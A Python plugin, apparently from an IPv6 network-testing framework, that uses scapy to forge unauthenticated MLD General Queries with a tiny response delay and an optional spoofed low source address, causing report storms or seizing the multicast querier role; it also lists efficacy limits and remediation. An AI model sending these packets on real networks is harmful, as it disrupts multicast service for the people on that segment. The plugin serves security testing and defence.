"""Rogue MLD querier / query flood (survey 2.5).

Root cause: MLD (RFC 2710 / RFC 3810) elects the router with the lowest link-local
address as the sole querier, and MLD messages are unauthenticated. Any host can inject
General Queries. Two abuses: send queries with a very low Maximum Response Delay so every
listener answers at once (a report storm), and/or source them from a low address to win
querier election and then control query timing - which, on switches doing MLD snooping,
dictates how long multicast forwarding entries survive. MLD messages carry a Hop-by-Hop
Router Alert (RFC 2711), included here.
"""
from __future__ import annotations

from scapy.layers.inet6 import ICMPv6MLQuery, ICMPv6MLQuery2, IPv6, RouterAlert

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class RogueQuerier(AttackPlugin):
    id = "mld-query-rogue"
    name = "Rogue MLD querier / query flood"
    category = "mld"
    aliases = ("mld-query", "rogue-querier")
    description = (
        "Inject MLD General Queries with a tiny Max Response Delay (report storm) and/or a "
        "low source to seize the querier role and control multicast forwarding timers."
    )
    survey_ref = "2.5"
    rfc_refs = ("RFC 2710", "RFC 3810", "RFC 2711")
    efficacy = (
        "Seizes the querier role only where no MLD-snooping querier guard or election protects "
        "the segment; a configured querier with a lower address, or querier-guard, wins."
    )
    severity = "medium"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("version", "MLD version", default="1", choices=["1", "2"]),
            PluginOption("group", "queried group (:: = General Query for all groups)",
                         default="::"),
            PluginOption("mrd", "Max Response Delay in ms (small => report storm)",
                         default=1, type=int),
            PluginOption("src", "override source link-local (low address wins querier election)",
                         default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        src_ip = ctx.opt("src") or ctx.src_ip
        group = ctx.opt("group", "::")
        mrd = int(ctx.opt("mrd", 1))
        # A General Query (group ::) goes to all-nodes ff02::1; a group-specific query is
        # sent to the queried group itself (RFC 2710 Sec 4, RFC 3810 Sec 5.1.15).
        dst = wire.ALL_NODES if group in ("::", "", None) else group

        if str(ctx.opt("version", "1")) == "2":
            query = ICMPv6MLQuery2(mrd=mrd, mladdr=group)
        else:
            query = ICMPv6MLQuery(mrd=mrd, mladdr=group)

        eth = wire.ether_for(dst, src_mac)
        ip = IPv6(src=src_ip, dst=dst, hlim=1)
        return [eth / ip / wire.hop_by_hop([RouterAlert(value=0)]) / query]

    def remediation(self) -> str:
        return (
            "Enable MLD snooping with querier/report rate-limiting and an explicit trusted "
            "querier; drop MLD from host ports claiming the querier role (router-guard)."
        )
